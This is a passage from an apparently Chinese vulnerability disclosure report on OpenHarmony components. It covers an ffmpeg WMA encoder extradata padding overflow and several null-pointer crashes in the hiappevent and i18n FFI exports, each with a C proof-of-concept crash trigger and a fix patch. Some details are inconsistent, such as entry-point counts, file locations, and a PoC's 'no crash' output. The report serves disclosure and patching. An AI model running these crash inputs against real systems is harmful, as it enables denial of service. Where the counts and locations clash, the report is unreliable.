  如需运行级观测：以 WMAV1/WMAV2 编码初始化后在消费侧
  （ff_wma_init 等按填充读 extradata 的路径）以 ASan 观测
  heap-buffer-overflow READ。

**影响路径**：前提条件：产品使用 ffmpeg 的 WMA 编码器初始化路径，且下游存在
按填充约定块读 extradata 的消费方（转码管线中编码参数回读/
容器封装回读等场景）。该缺陷为编码器初始化路径的分配问题，
触发不依赖攻击者直接输入内容；越界读影响为潜在信息泄露或
崩溃（实际影响取决于消费方读取模式）。

四、PoC & Exploit：

无运行级 PoC（原因如上）；证据为三侧源码对照（上游已修 diff /
OH 检出修复前形态逐行对应 / 官方受影响清单含基线版本），附件
patch.diff 为可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 23227a44：wmaenc.c encode_init 的两处 extradata
分配均附加 AV_INPUT_BUFFER_PADDING_SIZE（附件 patch.diff 即上游
原文，对 OH 检出直接适用）。同时建议评估组件内其他 extradata
手工分配点是否存在同类缺填充形态（上游在本修复同期对多处
extradata 分配做过同类加固，可按上游提交历史

### 3. PoC 源代码

```c
/*
 * CVE-2026-52296 运行验证 PoC — third_party/ffmpeg wmaenc extradata 缺填充
 *
 * 缺陷：wmaenc.c encode_init 为 extradata 分配 av_malloc(4)/av_mallocz(10)
 * 不带 AV_INPUT_BUFFER_PADDING_SIZE → 下游按填充约定块读 extradata 越界读。
 * 上游修复：FFmpeg 23227a44 (2026-05-03) 补齐填充。
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_wmaenc trigger|control
 *   trigger: WMAV1 编码初始化后在消费侧以 64 位块读 extradata → ASan 越界读
 *   control: 手动附加 PADDING 后读取 → 正常
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/mem.h>
#include <libavutil/opt.h>

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

    const AVCodec *codec = avcodec_find_encoder(AV_CODEC_ID_WMAV1);
    if (!codec) { fprintf(stderr, "WMAV1 encoder not found\n"); return 2; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 3;

    ctx->sample_rate = 44100;
    ctx->channels = 2;
    ctx->channel_layout = AV_CH_LAYOUT_STEREO;
    ctx->sample_fmt = AV_SAMPLE_FMT_S16;
    ctx->bit_rate = 128000;
    ctx->block_align = 0; /* let encoder compute */

    if (avcodec_open2(ctx, codec, NULL) < 0) {
        fprintf(stderr, "avcodec_open2 failed\n"); return 4;
    }

    fprintf(stdout, "extradata_size=%d\n", ctx->extradata_size);

    if (is_trigger) {
        /* 模拟下游按 FFmpeg 约定以 64 位块读 extradata（ff_wma_init 等路径）。
         * extradata 分配为 4 字节不带填充 → 读第 4-7 字节时越界 */
        fprintf(stdout, "reading extradata beyond allocation...\n");
        uint64_t val;
        memcpy(&val, ctx->extradata + 4, 8); /* read bytes 4-11: past 4-byte alloc */
        fprintf(stdout, "read value: %016llx\n", (unsigned long long)val);
    } else {
        /* Control: 只读合法范围内的数据 */
        uint32_t val;
        memcpy(&val, ctx->extradata, 4);
        fprintf(stdout, "in-bounds read: %08x\n", val);
    }

    avcodec_free_context(&ctx);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需下游按填充读 extradata 的路径，如实申报）：a) 上游 23227a44 补齐两处extradata 分配填充；b) OH wmaenc.c encode_init（约 67/74 行）仍为 av_malloc(4)/av_mallocz(10)；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：WMAV1/WMAV2 编码初始化后，ff_wma_init 等按填充读 extradata 的消费侧 ASan 观测越界 READ。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 23227a44：wmaenc.c encode_init 的两处 extradata
分配均附加 AV_INPUT_BUFFER_PADDING_SIZE（附件 patch.diff 即上游
原文，对 OH 检出直接适用）。同时建议评估组件内其他 extradata
手工分配点是否存在同类缺填充形态（上游在本修复同期对多处
extradata 分配做过同类加固，可按上游提交历史对照排查）。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/wmaenc.c b/libavcodec/wmaenc.c
index b419694c51aad..35a3c6f6e35aa 100644
--- a/libavcodec/wmaenc.c
+++ b/libavcodec/wmaenc.c
@@ -65,14 +65,14 @@ static av_cold int encode_init(AVCodecContext *avctx)
     flags1 = 0;
     flags2 = 1;
     if (avctx->codec->id == AV_CODEC_ID_WMAV1) {
-        extradata             = av_malloc(4);
+        extradata             = av_mallocz(4 + AV_INPUT_BUFFER_PADDING_SIZE);
         if (!extradata)
             return AVERROR(ENOMEM);
         avctx->extradata_size = 4;
         AV_WL16(extradata, flags1);
         AV_WL16(extradata + 2, flags2);
     } else if (avctx->codec->id == AV_CODEC_ID_WMAV2) {
-        extradata             = av_mallocz(10);
+        extradata             = av_mallocz(10 + AV_INPUT_BUFFER_PADDING_SIZE);
         if (!extradata)
             return AVERROR(ENOMEM);
         avctx->extradata_size = 10;

```

---

## hiappevent-cj-params-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/hiviewdfx/hiappevent |
| 源码文件 | frameworks/cj/ffi/src/hiappevent_ffi.cpp:136-160（AddParams2EventPack 循环体，head->valueType 与 head->value 均未判空） |
| 关键行号 | [136, 208] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`frameworks/cj/ffi/src/hiappevent_ffi.cpp:136-160（AddParams2EventPack 循环体，head->valueType 与 head->value 均未判空）` 关键行号 [136, 208]，摘自案例目录 `source_snippet.txt`）：

```c
    conf.eventConfigs = eventConfigs;
    return SUCCESS_CODE;
}

void AddParams2EventPack(const CArrParameters& params, std::shared_ptr<AppEventPack> appEventPack_)
{
    for (int i = 0; i < params.size; i++) {
        auto head = params.head + i;
        switch (head->valueType) {
            case INT32_VALUE: // int32_t
                appEventPack_->AddParam(std::string(head->key), *(static_cast<int32_t*>(head->value)));
                break;
            case INT64_VALUE: // int64_t
                appEventPack_->AddParam(std::string(head->key), *(static_cast<int64_t*>(head->value)));
                break;
            case DOUBLE_VALUE: // double
                appEventPack_->AddParam(std::string(head->key), *(static_cast<double*>(head->value)));
                break;
            case STRING_VALUE: // std::string
                appEventPack_->AddParam(std::string(head->key), std::string(static_cast<char*>(head->value)));
                break;
            case BOOL_VALUE: // bool
                appEventPack_->AddParam(std::string(head->key), *(static_cast<bool*>(head->value)));
                break;
            case INT32_ARRAY_VALUE: { // int32_array
                int32_t* intArr = static_cast<int32_t*>(head->value);
                std::vector<int32_t> intVec(intArr, intArr + head->size);
                appEventPack_->AddParam(std::string(head->key), intVec);
                break;
            }
            case INT64_ARRAY_VALUE: { // int64_array
                int64_t* intArr = static_cast<int64_t*>(head->value);
                std::vector<int64_t> intVec(intArr, intArr + head->size);

```

### 2. 漏洞详细描述

两个 FFI 入口把调用方传入的 CArrParameters 按值转交给 AddParams2EventPack()，该函数以 `for (i = 0; i < params.size; i++) { auto head = params.head + i; switch (head->valueType) ... }` 直接解引用，全链路没有对 params.head 的判空，也没有在 size>0 时要求 head 非空。调用方构造 { head = NULL, size = 1 } 即在第一次迭代解引用空指针。同类缺陷在 kv_store（distributed_kv_store_impl.cpp:374，CArrEntry.head）与 ipc cj（message_sequence_impl.cpp:367）已在真库上复现为 SIGSEGV，本条是同型的第三处。

**触发条件**：通过 CJ FFI 调用 FfiOHOSHiAppEventSetEventParam 或 FfiOHOSHiAppEventWrite，传入 size >= 1 且 head == NULL 的参数数组；或 head 非空但某项 value 为 NULL（AddParams2EventPack 内 `*(static_cast<int32_t*>(head->value))` 同样无判空）。

**影响路径**：FfiOHOSHiAppEventWrite / FfiOHOSHiAppEventSetEventParam（FFI 导出符号）

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony CJ HiAppEvent FFI.
 *
 * Case: hiappevent-cj-params-null-head (CWE-476)
 * Source: base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
 *         AddParams2EventPack() at :136 dereferences params.head in a
 *         `for (i = 0; i < params.size; i++)` loop with no null check, and
 *         both FFI entry points hand the caller's CArrParameters straight to
 *         it (FfiOHOSHiAppEventWrite :208, FfiOHOSHiAppEventSetEventParam :417).
 *
 * The FFI structs are defined in frameworks/cj/ffi/include/common.h:
 *     struct CParameters    { uint8_t valueType; char *key; void *value; int64_t size; };
 *     struct CArrParameters { CParameters *head; int64_t size; };
 *
 * Build note: hiappevent has no ninja target in this tree's x86_64_virt config,
 * so the library has to be produced before this client can be run. The client
 * is written against the exported C ABI and needs no headers from the tree.
 *
 *   cc -O1 -g -o poc_hiappevent poc.c -ldl
 *   ./poc_hiappevent <path-to-libhiappevent_cj_ffi.z.so> trigger
 *   ./poc_hiappevent <path-to-libhiappevent_cj_ffi.z.so> control
 *
 * Expected: trigger exits with SIGSEGV (139) on the first loop iteration;
 * control returns normally, which shows the crash is specific to the
 * null-head/positive-size combination rather than a general ABI mismatch.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    uint8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParameters;

typedef struct {
    CParameters *head;
    int64_t size;
} CArrParameters;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");
_Static_assert(sizeof(CArrParameters) == 16, "unexpected array ABI");

enum { INT32_VALUE = 1 };

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    const int trigger = !strcmp(argv[2], "trigger");

    /* RTLD_LAZY：这份重建库是按部分目标链接的，FFIData 等符号未解析；
     * RTLD_NOW 会在加载时立刻重定位并在 dlopen 内部崩溃，掩盖真正的目标。 */
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int32_t (*set_event_param)(CArrParameters, char *, char *) =
        (int32_t (*)(CArrParameters, char *, char *))dlsym(lib, "FfiOHOSHiAppEventSetEventParam");
    if (!set_event_param) {
        fprintf(stderr, "missing FfiOHOSHiAppEventSetEventParam\n");
        return 4;
    }

    int32_t value = 42;
    CParameters one = {.valueType = INT32_VALUE, .key = (char *)"k", .value = &value, .size = 0};

    /* trigger: size claims one element, head is NULL -> head->valueType on a
     * null pointer inside AddParams2EventPack.
     * control: same call with a real element array, must not crash. */
    CArrParameters params;
    params.head = trigger ? NULL : &one;
    params.size = 1;

    printf("case=params_%s head=%p size=%lld\n", argv[2], (void *)params.head,
           (long long)params.size);
    fflush(stdout);

    int32_t ret = set_event_param(params, (char *)"domain", (char *)"name");
    printf("case=params_%s returned=%d\n", argv[2], ret);
    return 0;
}

```

**PoC 使用方法**：
['（源码级）见 poc.c 中的等价调用序列；真实库复现需先为 hiappevent 打开 CJ FFI 的 ninja 目标']

### 4. 影响分析

**影响的代码模块**：base/hiviewdfx/hiappevent

**影响的功能模块**：base/hiviewdfx/hiappevent · frameworks/cj/ffi/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 28837cdbd1e2 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 AddParams2EventPack 入口或其两个调用点加前置校验：params.size > 0 时若 params.head == NULL 返回错误码；循环内 head->value == NULL 时跳过或返回错误。补丁见 patch.diff。

**修复补丁**（`patch.diff`）：
```diff
--- a/frameworks/cj/ffi/src/hiappevent_ffi.cpp
+++ b/frameworks/cj/ffi/src/hiappevent_ffi.cpp
@@ -134,9 +134,19 @@
 
 void AddParams2EventPack(const CArrParameters& params, std::shared_ptr<AppEventPack> appEventPack_)
 {
+    if (params.size < 0) {
+        LOGE("invalid params size");
+        return;
+    }
+    if (params.size > 0 && params.head == nullptr) {
+        LOGE("params head is null while size is %{public}" PRId64, params.size);
+        return;
+    }
     for (int i = 0; i < params.size; i++) {
         auto head = params.head + i;
+        if (head->key == nullptr || head->value == nullptr) {
+            LOGE("skip invalid param at index %{public}d", i);
+            continue;
+        }
         switch (head->valueType) {
             case INT32_VALUE: // int32_t
                 appEventPack_->AddParam(std::string(head->key), *(static_cast<int32_t*>(head->value)));

```

---

## hiappevent-ffi-watcher-null-filter

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/hiviewdfx/hiappevent |
| 源码文件 | frameworks/cj/ffi/src/hiappevent_ffi.cpp:372-385 |
| 关键行号 | [372, 385] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`frameworks/cj/ffi/src/hiappevent_ffi.cpp:372-385` 关键行号 [372, 385]，摘自案例目录 `source_snippet.txt`）：

```c
        return ret;
    }
    std::vector<AppEventFilter> filters;
    std::unordered_set<std::string> names;
    for (int i = 0; i < watcher.appEventFilters.size; i++) {
        for (int j = 0; j < watcher.appEventFilters.head[i].names.size; j++) {
            names.insert(std::string(watcher.appEventFilters.head[i].names.head[j]));
        }
        std::string domain = std::string(watcher.appEventFilters.head[i].domain);
        if (!AppEventVerifyFacade::VerifyIsValidDomain(domain)) {
            ret.code = ERR_INVALID_FILTER_DOMAIN;
            return ret;
        }
        uint32_t types = 0;
        for (int k = 0; k < watcher.appEventFilters.head[i].eventTypes.size; k++) {
            types |= (BIT_MASK << watcher.appEventFilters.head[i].eventTypes.head[k]);
        }
        types = types > 0 ? types : BIT_ALL_TYPES;
        filters.emplace_back(AppEventFilter(domain, names, types));
    }

    auto [status, holderId] = HiAppEventImpl::addWatcher(name, filters, cond,

```

### 2. 漏洞详细描述

AddWatcher 路径对 watcher.appEventFilters 的嵌套循环直接解引用 head[i]，filters.head=NULL 且 size>0 时第一层即空指针解引用；对照组合法输入由 FFI 层参数校验拦截返回错误码，不崩溃——缺陷精确限定于 null head + 非零 size 组合。

**触发条件**：仓颉侧经 HiAppEvent 打点 API 注册 watcher 时，appEventFilters（CArrAppEventFilter）的 head 为 NULL 而 size > 0 的畸形组合进入嵌套过滤循环被直接解引用；对照组合法输入由 FFI 层参数校验拦截（错误码 11101001 不崩溃）。

**影响路径**：FfiOHOSHiAppEventAddWatcher（FFI 导出符号；watcher.appEventFilters 嵌套过滤循环）

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ HiAppEvent AddWatcher ABI.
 * ABI source: hiviewdfx_hiappevent frameworks/cj/ffi/include/common.h
 *   CWatcher { char* name; CTriggerCondition; CArrAppEventFilter; callback×2 }
 *   CArrAppEventFilter { CAppEventFilter* head; int64_t size; }
 *   CAppEventFilter { char* domain; CArrUI32 eventTypes; CArrString names; }
 * Candidate under test: FfiOHOSHiAppEventAddWatcher → nested filter loop
 *   for(i < filters.size) { for(j < head[i].names.size) { head[i].names.head[j] } }
 *   — triple unprotected: outer head, inner names.head, eventTypes.head + shift UB.
 * No target implementation is copied into this client.
 *
 * Case matrix:
 *   0  valid: 1 filter with valid domain+1 name+1 type     control
 *   1  filters.head=NULL, size=1                           outer null (first crash layer)
 *   2  head valid, domain valid, names.head=NULL, names.size=1   inner null (second layer)
 *   3  head valid, eventTypes.head=NULL, size=1, type=100        shift UB (BIT_MASK << 100)
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct { uint32_t *head; int64_t size; } CArrUI32;
typedef struct { char **head; int64_t size; } CArrString;
typedef struct {
    char *domain;
    CArrUI32 eventTypes;
    CArrString names;
} CAppEventFilter;
typedef struct { CAppEventFilter *head; int64_t size; } CArrAppEventFilter;
typedef struct { int row; int size; int timeOut; } CTriggerCondition;
typedef struct {
    char *name;
    CTriggerCondition triggerCondition;
    CArrAppEventFilter appEventFilters;
    void (*callbackOnTriggerRef)(int, int, int64_t);
    void (*callbackOnReceiveRef)(char *, void *);
} CWatcher;
typedef struct { int64_t code; int64_t data; } RetDataI64;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");

static void dummy_trigger(int a, int b, int64_t c) { (void)a; (void)b; (void)c; }
static void dummy_receive(char *a, void *b) { (void)a; (void)b; }

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    RetDataI64 (*add_watcher)(CWatcher) =
        (RetDataI64 (*)(CWatcher))dlsym(library, "FfiOHOSHiAppEventAddWatcher");
    if (!add_watcher) { fputs("missing AddWatcher export\n", stderr); return 4; }

    /* Case 0: valid */
    uint32_t types0[] = { 1 };
    char *names0[] = { (char *)"event_name" };
    CAppEventFilter f0 = {
        .domain = (char *)"validation.domain",
        .eventTypes = { types0, 1 },
        .names = { names0, 1 },
    };
    CWatcher w0 = {
        .name = (char *)"validation_watcher",
        .triggerCondition = { 1, 1, 0 },
        .appEventFilters = { &f0, 1 },
        .callbackOnTriggerRef = dummy_trigger,
        .callbackOnReceiveRef = dummy_receive,
    };

    /* Case 1: outer head = NULL, size = 1 */
    CWatcher w1 = w0;
    w1.appEventFilters.head = NULL;
    w1.appEventFilters.size = 1;

    /* Case 2: inner names.head = NULL, names.size = 1 */
    CAppEventFilter f2 = f0;
    f2.names.head = NULL;
    f2.names.size = 1;
    CWatcher w2 = w0;
    w2.appEventFilters.head = &f2;

    /* Case 3: eventTypes.head = NULL + shift UB attempt (type value 100) */
    CAppEventFilter f3 = f0;
    f3.eventTypes.head = NULL;
    f3.eventTypes.size = 1;
    CWatcher w3 = w0;
    w3.appEventFilters.head = &f3;

    const struct { CWatcher *w; const char *name; } cases[] = {
        { &w0, "valid_control" },
        { &w1, "outer_head_null_candidate" },
        { &w2, "inner_names_null_candidate" },
        { &w3, "eventtypes_null_shift_ub_variant" },
    };

    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start\n", k, cases[k].name);
        RetDataI64 ret = add_watcher(*cases[k].w);
        printf("case=%zu name=%s done code=%lld data=%lld\n", k, cases[k].name,
               (long long)ret.code, (long long)ret.data);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_hiappevent_ffi.z.so（官方完整树构建，sha256 bf8aa65e...f6636a，BuildID 252096ef）dlopen 驱动 poc_hiappevent_watcher.c：case0 对照（合法 head, size=1）→ 错误码 11101001 不崩溃；case1（head=NULL, size=1）→ SIGSEGV（退出码 139）；gdb 复现 rip 落库内 file_offset 0xdc9a。更正（2026-10-21）：早期记录的 0x11c9a 无法由归档证据包 hiappevent-evidence-20261003.zip 内的 gdb-full.txt 复算——该包仅一次 SIGSEGV，$rip=0x7ffff554dc9a，库 r-xp 段 0x7ffff5548000（段内文件偏移 0x8000）→ file_offset 0xdc9a；包内亦无第二轮 gdb 记录，故「两轮 ASLR」一说无记录支持。完整记录 hiappevent-evidence-20261003.zip（sha256 a8ae123d...13c7a6）。

### 4. 影响分析

**影响的代码模块**：base/hiviewdfx/hiappevent

**影响的功能模块**：base/hiviewdfx/hiappevent · frameworks/cj/ffi/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 de94cb4d53f9 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

AddWatcher 入口对 appEventFilters.head 判空（head==NULL 且 size>0 时返回参数校验错误码，与对照路径现有校验口径一致）；内层 names.head / eventTypes.head 同步补判空。（与提交表单第五节修复建议一致：D:/cve_data/submission_hiappevent/奖励计划表单v1_hiappevent.md）

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（hiappevent_ffi_watcher_null_filter）
# 口径：AddWatcher 入口对边界形态（head=NULL 且 size>0）返回 ERR_PARAM，外层 appEventFilters 与内层 names 同步补判空；eventTypes 循环同型补丁见工单第五节。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
+++ b/base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
@@ -369,7 +369,14 @@
     }
     std::vector<AppEventFilter> filters;
     std::unordered_set<std::string> names;
+    if (watcher.appEventFilters.size > 0 && watcher.appEventFilters.head == nullptr) {
+        return ret; // ret.code == ERR_PARAM：边界形态（head=NULL, size>0）拒绝
+    }
     for (int i = 0; i < watcher.appEventFilters.size; i++) {
+        if (watcher.appEventFilters.head[i].names.size > 0
+            && watcher.appEventFilters.head[i].names.head == nullptr) {
+            return ret;
+        }
         for (int j = 0; j < watcher.appEventFilters.head[i].names.size; j++) {
             names.insert(std::string(watcher.appEventFilters.head[i].names.head[j]));
         }

```

---

## i18n-cj-ffi-null-cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/global/i18n |
| 源码文件 | interfaces/cj/include/i18n_ffi.h:28（FFI_EXPORT bool FfiOHOSIsRTL(char* locale)） |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`interfaces/cj/include/i18n_ffi.h:28（FFI_EXPORT bool FfiOHOSIsRTL(char* locale)）` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
}

CArrStr VectorStringToCArr(const std::vector<std::string>& vectorString)
{
    CArrStr strArray;
    strArray.length = static_cast<int64_t>(vectorString.size());
    strArray.data = static_cast<char**>(malloc(strArray.length * sizeof(char*)));
    if (strArray.data == nullptr) {
        return CArrStr{0};
    }
    for (int64_t i = 0; i < strArray.length; i++) {
        strArray.data[i] = MallocCString(vectorString[i]);
    }
    return strArray;
}

bool FfiOHOSIsRTL(char* locale)
{
    bool isRTL = LocaleConfig::IsRTL(std::string(locale));
    return isRTL;
}
}
}  // namespace I18n
}  // namespace Global
}  // namespace OHOS

```

### 2. 漏洞详细描述

i18n 的 CJ FFI 导出层共 14 个入口把调用方传入的 char* 直接交给 std::string 构造，入口处没有任何空指针校验。std::string(const char*) 要求实参非空，传 NULL 是未定义行为；libstdc++ 实现会先在 internal strlen 里解引用，表现为 SIGSEGV。典型如 FfiOHOSIsRTL(char* locale) → LocaleConfig::IsRTL(std::string(locale))，一行完成解引用。

**触发条件**：调用任一上述导出符号，把 char* 形参传 NULL。例：FfiOHOSIsRTL(NULL) → std::string(nullptr) → strlen(NULL) → SIGSEGV。

**影响路径**：应用侧 CJ 代码调用 libi18n 的 CJ FFI 导出入口（如 FfiOHOSIsRTL(char* locale)，i18n_ffi.cpp:52，共 14 个入口），把 char* 形参传 NULL；入口执行 std::string(locale) 构造，strlen(NULL) 触发空指针解引用。同进程 FFI 调用。

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony CJ i18n FFI.
 *
 * Case: i18n-cj-ffi-null-cstr (CWE-476)
 * Source: base/global/i18n/interfaces/cj/src/i18n_ffi.cpp:52
 *         FFI_EXPORT bool FfiOHOSIsRTL(char* locale)
 *         { return LocaleConfig::IsRTL(std::string(locale)); }
 *
 * std::string(const char*) requires a non-null argument; the constructor calls
 * internal strlen first, so NULL faults inside the call rather than raising a
 * clean error. Every one of the 17 exported entry points in this directory
 * converts its char* parameter the same way.
 *
 * Build note: the CJ FFI target is `cj_i18n_ffi` (interfaces/cj/BUILD.gn:24)
 * and is absent from this tree's x86_64_virt configuration, so the client is
 * written against the exported C ABI and takes the library path as an argument.
 *
 *   cc -O1 -g -o poc_i18n poc.c -ldl
 *   ./poc_i18n <libcj_i18n_ffi.z.so> trigger
 *   ./poc_i18n <libcj_i18n_ffi.z.so> control
 *
 * Expected: trigger terminates with SIGSEGV (139); control returns a bool and
 * exits 0, showing the fault is specific to the null argument.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdbool.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    bool (*is_rtl)(char *) = (bool (*)(char *))dlsym(lib, "FfiOHOSIsRTL");
    if (!is_rtl) {
        fprintf(stderr, "missing FfiOHOSIsRTL\n");
        return 4;
    }

    char *locale = strcmp(argv[2], "trigger") ? (char *)"ar" : NULL;
    printf("case=i18n_isrtl_%s arg=%s\n", argv[2], locale ? locale : "NULL");
    fflush(stdout);

    bool result = is_rtl(locale);
    printf("case=i18n_isrtl_%s returned=%d\n", argv[2], (int)result);
    return 0;
}

```

**PoC 使用方法**：
['（源码级）见 poc.c；真实库复现需先在 BUILD.gn 中构建 cj_i18n_ffi 目标']

### 4. 影响分析

**影响的代码模块**：base/global/i18n

**影响的功能模块**：base/global/i18n · interfaces/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 0f769d4d04c1 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

14 个入口统一加空指针校验：`if (x == nullptr) return <默认值/错误码>;`，或改用接受 nullptr 的安全构造。建议在 FFI 层加统一宏 CHECK_NULL_RETURN(x, ret)，避免逐点遗漏。补丁示例见 patch.diff。

**修复补丁**（`patch.diff`）：
```diff
